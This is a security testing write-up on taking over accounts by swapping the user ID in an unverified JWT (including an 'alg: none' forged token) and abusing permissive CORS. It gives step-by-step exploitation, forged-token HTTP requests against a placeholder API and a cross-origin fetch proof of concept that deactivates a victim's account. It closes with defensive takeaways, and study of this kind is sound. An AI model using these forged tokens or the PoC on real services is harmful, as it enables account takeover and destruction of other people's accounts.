# Account Takeover via JWT User ID Manipulation + CORS Bypass

## Overview

JWT authorizing sensitive actions w/o signature validation → modify `uid` claim to target any user. Permissive CORS → cross-origin drive-by.

## Indicators of Vulnerability

- Sensitive action endpoints (deactivation, deletion, password reset) accepting JWT via query param or `Authorization` header
- JWTs with user ID embedded in payload (`uid`, `sub`, `user_id`)
- API endpoints returning `Access-Control-Allow-Origin: *` or reflecting request `Origin` without restriction
- Server accepts modified tokens without rejecting mismatched signatures or `none` algorithm

## Exploitation Methodology

1. Authenticate as attacker account, initiate sensitive action (e.g., deactivation) through UI.
2. Intercept request in Caido, capture JWT `access_token`.
3. Decode at `https://jwt.io/#debugger-io` — inspect payload for user ID claim.
4. Modify claim to victim's user ID, re-encode (test with original signature, blank signature, and `alg: none`).
5. Replay to sensitive endpoint with modified token.
6. If server accepts → signature validation absent.
7. Test CORS separately: cross-origin preflight or credentialed `fetch()` to confirm arbitrary origins permitted.

## Example Requests and Responses

**Step 1 — Capture deactivation request:**

```http
POST /unregister?access_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjEyMzQ1fQ.SIG HTTP/1.1
Host: api.target.example.com
Origin: https://target.example.com
Content-Type: application/json
```

**Step 2 — Decode JWT payload:**

```json
{
  "uid": 12345   // attacker's own user ID
}
```

**Step 3 — Modify and re-encode:**

```json
{
  "uid": 67890   // victim's user ID
}
```

For `alg: none` — set header to `{"alg":"none","typ":"JWT"}`, omit signature:
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjY3ODkwfQ.
```

**Step 4 — Replay with modified token:**

```http
POST /unregister?access_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjY3ODkwfQ. HTTP/1.1
Host: api.target.example.com
Origin: https://attacker.example.com
```

**Step 5 — CORS headers:**

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true  # misconfigured alongside wildcard
```

**Cross-origin PoC:**

```javascript
fetch('https://api.target.example.com/unregister?access_token=<MODIFIED_TOKEN>', {
  method: 'POST',
  credentials: 'include'
}).then(r => r.json()).then(console.log);
```

## Validation

- Confirm victim account deactivated/deleted by attempting login after attack.
- Confirm CORS: response includes permissive `Access-Control-Allow-Origin` for arbitrary `Origin`.
- Demonstrate chain: cross-origin fetch with modified JWT → server acts on victim account → victim cannot log in.

## Key Takeaways

- Always validate JWT signatures server-side; never accept `alg: none`.
- Sensitive destructive actions must authorize requesting user against resource owner — validating token format is not sufficient.
- CORS misconfigs on destructive endpoints enable cross-origin drive-by attacks.
- When testing deactivation/deletion: decode JWT, swap user ID, replay with original signature, blank signature, and `alg: none` — any acceptance = missing validation.
